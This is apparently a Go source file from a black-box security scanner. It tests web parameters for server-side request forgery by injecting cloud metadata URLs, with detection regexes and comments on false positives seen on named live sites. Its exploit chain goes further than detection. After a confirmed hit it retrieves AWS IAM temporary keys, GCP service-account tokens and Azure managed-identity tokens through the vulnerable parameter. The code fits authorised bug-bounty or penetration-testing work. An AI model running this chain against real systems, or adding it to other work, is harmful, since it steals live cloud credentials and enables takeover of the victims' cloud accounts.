package ssrf

import (
	"context"
	"fmt"
	"net/url"
	"regexp"
	"strings"
)

// alphanumericOnly returns s with every character that isn't an ASCII
// letter or digit removed -- same helper this project's cmdinjection/
// ssti/lfirce marker-echo checks already use for the identical
// reflection-survives-transform risk.
func alphanumericOnly(s string) string {
	return strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') {
			return r
		}
		return -1
	}, s)
}

// cloudMetadataPayload is one cloud provider's instance-metadata
// endpoint. matches confirms the response body contains that
// provider's own unmistakable field names, never a bare status-code
// guess (a proxy/generic error page can easily return 200 for any
// URL).
//
// Note on GCP/Azure's header requirement: both providers' metadata
// endpoints reject a request with no "Metadata-Flavor"/"Metadata"
// header, specifically to make this exact SSRF-to-metadata-leak
// technique harder. That header would need to be set on the VULNERABLE
// APPLICATION's own internal fetch call, not on bbtool's request to
// that application -- bbtool has no way to influence what headers the
// target's internal HTTP client sends, so a real GCP/Azure SSRF can
// exist here and still show no finding if that app's own fetcher
// doesn't happen to include the required header. This is a genuine,
// unavoidable limitation of black-box testing, not a bug -- kept in
// the payload list anyway since some real deployments (GCP's older
// beta metadata API, or a webhook-tester feature that passes through
// caller-supplied headers) answer without it.
type cloudMetadataPayload struct {
	provider string
	url      string
	matches  func(body string) bool
}

// These regexes were tightened after a real false-positive audit
// (2026-09-08) found several used dangerously generic single-field
// terms with no other confirming context -- "accountId", a bare
// "instance"/"region" JSON key, "subscriptionId" -- each common enough
// in ordinary, unrelated billing/user-account/localization API
// responses to misreport a non-vulnerable target's own generic 200
// JSON as confirmed cloud-metadata leakage. Each provider's real
// metadata schema returns several of its own distinctive fields
// together in one response, so requiring that combination (rather than
// any single generic term alone) costs no real true-positive coverage.
//
// A second, distinct false-positive class was found live on
// remap101.co.uk (2026-09-21), recurring the SAME underlying mechanism
// already once caught on ems.dotsquares.com (see
// TestTest_NoFindingWhenGCPPayloadURLOnlyReflectedURLEncoded's own doc
// comment) but through a DIFFERENT encoding that mechanism's existing
// stripping didn't cover: a WooCommerce "WOOF" products-filter plugin
// JSON-encodes the current request's raw query string into an inline
// `wp_localize_script`-style JS variable on every page load (escaping
// "/" as "\/", standard PHP json_encode() behavior) -- since none of
// testMetadataParam's three existing strip passes (raw literal,
// percent-encoded, alphanumeric-only) match a backslash-escaped
// reflection, "computeMetadata" (part of the GCP payload URL's own
// text, and containing no "/" itself so it survives JSON-escaping of
// its NEIGHBORING characters completely unscathed) satisfied the old
// gcpStrongRe on its own, firing a Critical "confirmed" finding for
// every single parameter name tried against a page that never made any
// server-side fetch at all.
//
// Rather than add a 5th, 6th, ... specific encoding to keep stripping
// (an unbounded whack-a-mole against however creatively a future
// plugin might encode its reflection), every "strong enough alone"
// term below was re-audited against a stronger structural invariant:
// a term must be impossible to produce by reflecting ANY of that
// provider's own payload URL text back, in ANY encoding -- i.e. it
// must name a field that only ever appears in the metadata service's
// OWN RETURNED DATA, never in the request path/query that reached it.
// (AWS's previous "iam/security-credentials" and Packet's "packet.net"
// alternatives were both removed for the exact same reason: both are
// literal substrings of that provider's own payload URL.) This closes
// the false-positive class structurally, independent of stripping
// coverage -- the JSON-escape strip below is added anyway as cheap
// defense in depth, not as the primary fix.
var awsMetadataRe = regexp.MustCompile(`(?i)"instance-id"|"instanceId"|ami-id`)

// AWSMetadataRe is exported so other modules that also need to
// recognize a genuine AWS instance-metadata response (xxe.go, for its
// own SSRF-via-XXE metadata-read check) can import this single copy
// instead of hand-maintaining their own -- a hand-maintained duplicate
// already drifted out of sync once (xxe.go's copy still had the
// since-removed "iam/security-credentials" term as of 2026-09-22, see
// awsMetadataRe's own history above for why that term was removed).
var AWSMetadataRe = awsMetadataRe
var gcpStrongRe = regexp.MustCompile(`(?i)"numericprojectid"|"serviceaccounts"|"machinetype"|"cpuplatform"`)
var doMetadataRe = regexp.MustCompile(`(?i)"droplet_id"|digitalocean`)
var azureMetadataRe = regexp.MustCompile(`(?i)"vmId"|"azEnvironment"|compute.*"location"`)
var oracleMetadataRe = regexp.MustCompile(`(?i)"availabilityDomain"|"compartmentId"|"ociAdName"`)
var packetMetadataRe = regexp.MustCompile(`(?i)"hostname"\s*:\s*".+"\s*,\s*"iqn"|equinix`)

// gcpMetadataMatch trusts gcpStrongRe's unambiguous terms alone, but
// falls back to requiring "instance" AND "project" keys to co-occur --
// a bare "instance": key alone is too generic (matches any JSON with a
// key literally named "instance"), but GCP's own recursive metadata
// format always nests instance data as a SIBLING of a "project" key in
// the same response, so requiring both together is a realistic,
// GCP-specific signal a coincidental unrelated "instance" field
// elsewhere won't also satisfy. Neither "instance" nor "project" is a
// substring of either GCP payload URL, so this fallback is already
// immune to the reflection class described above.
func gcpMetadataMatch(body string) bool {
	if gcpStrongRe.MatchString(body) {
		return true
	}
	lower := strings.ToLower(body)
	return strings.Contains(lower, `"instance"`) && strings.Contains(lower, `"project"`)
}

// alibabaMetadataMatch requires at least two of Alibaba's own
// meta-data path names to co-occur -- any single one of these
// (especially "image-id") is too generic on its own (a product-photo
// API field, say), but a genuine Alibaba meta-data listing response
// contains all of them together.
func alibabaMetadataMatch(body string) bool {
	lower := strings.ToLower(body)
	terms := []string{"instance-id", "image-id", `"region-id"`}
	matched := 0
	for _, t := range terms {
		if strings.Contains(lower, t) {
			matched++
		}
	}
	return matched >= 2
}

// awsIAMSecurityCredentialsURL is checked by exact string equality
// (not just "contains iam/security-credentials/") after a match, to
// chain one step further -- see testMetadataParam's own doc comment.
const awsIAMSecurityCredentialsURL = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

// gcpServiceAccountTokenURL and azureManagedIdentityTokenURL are the
// same "one step further" follow-up as awsIAMSecurityCredentialsURL,
// for the other two providers whose metadata service also hands out a
// live OAuth token for the instance's own identity: GCP's default
// service account token endpoint, and Azure's managed-identity IMDS
// token endpoint. Reaching either one is enough to hand the raw
// response through the same secretscan/correlate pipeline every other
// leaked-secret source in this project already goes through, which
// independently confirms the token against that provider's own
// identity API (Google's tokeninfo, Azure Resource Manager) -- see
// internal/correlate/cloudtoken.go.
const gcpServiceAccountTokenURL = "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"
const azureManagedIdentityTokenURL = "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F"

// gcpAccessTokenRe requires GCP's own unmistakable "ya29." access-token
// prefix, not a bare generic "access_token" JSON field -- plenty of
// unrelated OAuth responses use that exact same field name, but only
// Google issues a token shaped like this.
var gcpAccessTokenRe = regexp.MustCompile(`"access_token"\s*:\s*"(ya29\.[0-9A-Za-z_\-\.]+)"`)

// looksLikeAzureIMDSToken requires "expires_on" alongside "access_token"
// -- Azure's Instance Metadata Service is the one token response shape
// that names its expiry field "expires_on" (a Unix-timestamp string)
// rather than the "expires_in" name every standard OAuth token
// response uses, so this rules out a coincidental unrelated JSON blob
// that merely happens to also contain a field literally named
// "access_token".
func looksLikeAzureIMDSToken(body string) bool {
	return strings.Contains(body, `"access_token"`) && strings.Contains(body, `"expires_on"`)
}

// fetchGCPServiceAccountToken and fetchAzureManagedIdentityToken try the
// next hop after a confirmed GCP/Azure metadata leak, through the SAME
// vulnerable SSRF vector (get) the original leak itself used -- see
// the package doc comment on cloudMetadataPayload for why this can
// legitimately come back empty even on a real, exploitable SSRF (the
// required Metadata-Flavor/Metadata header has to be sent by the
// VULNERABLE APPLICATION's own internal fetch, not by bbtool). Pure
// upside either way: the underlying metadata-leak Finding already
// stands on its own regardless of whether this succeeds.
func fetchGCPServiceAccountToken(get func(string) (fetchResult, string, error)) string {
	res, _, err := get(gcpServiceAccountTokenURL)
	if err != nil || res.status < 200 || res.status >= 300 || !gcpAccessTokenRe.MatchString(res.body) {
		return ""
	}
	return res.body
}

func fetchAzureManagedIdentityToken(get func(string) (fetchResult, string, error)) string {
	res, _, err := get(azureManagedIdentityTokenURL)
	if err != nil || res.status < 200 || res.status >= 300 || !looksLikeAzureIMDSToken(res.body) {
		return ""
	}
	return res.body
}

var cloudMetadataPayloads = []cloudMetadataPayload{
	{"AWS", "http://169.254.169.254/latest/meta-data/", awsMetadataRe.MatchString},
	{"AWS", awsIAMSecurityCredentialsURL, awsMetadataRe.MatchString},
	{"Google Cloud", "http://metadata.google.internal/computeMetadata/v1beta1/?recursive=true", gcpMetadataMatch},
	{"Google Cloud", "http://169.254.169.254/computeMetadata/v1beta1/project/project-id", gcpMetadataMatch},
	{"DigitalOcean", "http://169.254.169.254/metadata/v1.json", doMetadataRe.MatchString},
	{"Azure", "http://169.254.169.254/metadata/instance?api-version=2017-04-02", azureMetadataRe.MatchString},
	{"Alibaba Cloud", "http://100.100.100.200/latest/meta-data/", alibabaMetadataMatch},
	{"Oracle Cloud", "http://192.0.0.192/latest/meta-data/", oracleMetadataRe.MatchString},
	{"Packet/Equinix Metal", "https://metadata.packet.net/metadata", packetMetadataRe.MatchString},
}

// testMetadataParam tries every cloudMetadataPayload through get,
// stopping at the first response whose body contains that provider's
// own real metadata field names.
func testMetadataParam(ctx context.Context, paramName string, get func(string) (fetchResult, string, error)) *Finding {
	for _, mp := range cloudMetadataPayloads {
		if ctx.Err() != nil {
			return nil
		}
		res, testURL, err := get(mp.url)
		if err != nil || res.status < 200 || res.status >= 300 {
			continue
		}
		// Strip every reflected form of the payload URL itself before
		// matching -- a real false positive, caught live against
		// ems.dotsquares.com: "computeMetadata" is part of the GCP
		// payload URL's OWN TEXT, so a page that reflects the current
		// request's URL/query-string ANYWHERE (a canonical link, a
		// "current page" tracking field, an error message showing what
		// was requested) trivially "confirms" GCP metadata leakage from
		// nothing more than echoing its own attacker-supplied input --
		// completely independent of whether the server ever fetched
		// anything. The literal string alone isn't enough: letters
		// never get percent-encoded, so "computeMetadata" survives a
		// URL-encoded reflection of the whole payload URL completely
		// unchanged, and it likewise survives a reflection that strips
		// special characters (the exact WordPress sanitize_title()-
		// style transform found on viezu.com) since it has none to
		// strip. Strip the raw literal, its URL-encoded form, and its
		// alphanumeric-only reduction -- the same three-way strip this
		// project's marker-echo RCE checks (cmdinjection/ssti/lfirce)
		// already use for the identical reflection-survives-transform
		// risk.
		stripped := strings.ReplaceAll(res.body, mp.url, "")
		stripped = strings.ReplaceAll(stripped, url.QueryEscape(mp.url), "")
		stripped = strings.ReplaceAll(stripped, alphanumericOnly(mp.url), "")
		// A 4th reflection encoding, found live on remap101.co.uk
		// (2026-09-21): a JSON-string-encoded reflection (PHP's
		// json_encode(), used pervasively by WordPress/WooCommerce's
		// own wp_localize_script-style inline <script> data) escapes
		// "/" as "\/" -- none of the three strips above match that.
		stripped = strings.ReplaceAll(stripped, strings.ReplaceAll(mp.url, "/", `\/`), "")
		if !mp.matches(stripped) {
			continue
		}
		finding := &Finding{
			Title:    fmt.Sprintf("SSRF confirmed: %s instance metadata leaked via parameter %s", mp.provider, paramName),
			Severity: SeverityCritical, Exploited: true,
			Description: fmt.Sprintf("Setting parameter %q to %s made the server fetch it server-side and return %s's own "+
				"real, unmistakable instance metadata fields in the response -- confirmed by content, not a guessed status "+
				"code. Cloud instance metadata commonly includes IAM/service-account credentials, which an attacker could "+
				"use to pivot into the cloud account itself; this is one of the highest-impact SSRF outcomes possible.",
				paramName, mp.url, mp.provider),
			// Full body, not a short prefix -- see this package's own
			// fileread.go for why: a short prefix hides exactly the
			// content (deep in a large, unrelated page) that would have
			// let a human immediately recognize the remap101.co.uk false
			// positive above for what it was. fetchResult's own read
			// already caps this at 256KB (see ssrf.go's fetch).
			Evidence: res.body,
			URL:      testURL, RawRequest: res.rawReq,
		}

		// Exploit chain, one step further: ANY confirmed cloud metadata
		// leak means the metadata service is reachable through this
		// exact SSRF vector, so each provider gets its own follow-up to
		// turn "metadata leaked" into "here is a live, independently-
		// confirmed cloud credential" -- pure upside, since the Finding
		// above already stands on its own regardless of whether the
		// follow-up succeeds. When it does, LeakedContent carries the
		// raw credential/token JSON for the caller (scan.go) to run
		// through the same secretscan/correlate pipeline every other
		// leaked-secret source already goes through, which independently
		// confirms it against that provider's own identity API -- never
		// just "a leak happened."
		switch mp.provider {
		case "AWS":
			// Separately try the IAM security-credentials LISTING
			// endpoint (reusing the already-fetched body if THIS was
			// that same URL, to avoid a redundant request) and, if it
			// names a role, fetch that role's ACTUAL temporary
			// credentials (AccessKeyId/SecretAccessKey/Token), confirmed
			// live later via correlate's own STS GetCallerIdentity check.
			roleListingBody := stripped
			if mp.url != awsIAMSecurityCredentialsURL {
				if listRes, _, listErr := get(awsIAMSecurityCredentialsURL); listErr == nil && listRes.status >= 200 && listRes.status < 300 {
					roleListingBody = listRes.body
				} else {
					roleListingBody = ""
				}
			}
			if roles := extractAWSRoleNames(roleListingBody); len(roles) > 0 {
				credRes, _, credErr := get(awsIAMSecurityCredentialsURL + roles[0])
				if credErr == nil && credRes.status >= 200 && credRes.status < 300 &&
					strings.Contains(credRes.body, "AccessKeyId") && strings.Contains(credRes.body, "SecretAccessKey") {
					finding.LeakedContent = credRes.body
				}
			}
		case "Google Cloud":
			// GCP's default service account token endpoint hands out a
			// live OAuth access token for this instance's own identity
			// -- confirmed later against Google's own tokeninfo endpoint
			// (see correlate.checkGCPAccessToken).
			if tokenBody := fetchGCPServiceAccountToken(get); tokenBody != "" {
				finding.LeakedContent = tokenBody
			}
		case "Azure":
			// Azure's managed-identity IMDS endpoint hands out a live
			// Azure AD access token for this instance's own managed
			// identity -- confirmed later against Azure Resource
			// Manager's /subscriptions endpoint (see
			// correlate.checkAzureManagedIdentityToken).
			if tokenBody := fetchAzureManagedIdentityToken(get); tokenBody != "" {
				finding.LeakedContent = tokenBody
			}
		}
		return finding
	}
	return nil
}

// awsRoleNameRe matches one line of the IAM security-credentials
// listing endpoint's plain-text response (one role name per line) --
// AWS role names are restricted to this exact character set.
var awsRoleNameRe = regexp.MustCompile(`^[A-Za-z0-9+=,.@_-]{1,64}$`)

// extractAWSRoleNames returns every line of body that's shaped like a
// real IAM role name, skipping blank lines and anything that doesn't
// fit AWS's own role-name character restrictions (guards against
// treating an unrelated reflected/error page as a role listing).
func extractAWSRoleNames(body string) []string {
	var out []string
	for _, line := range strings.Split(strings.TrimSpace(body), "\n") {
		line = strings.TrimSpace(line)
		if line != "" && awsRoleNameRe.MatchString(line) {
			out = append(out, line)
		}
	}
	return out
}

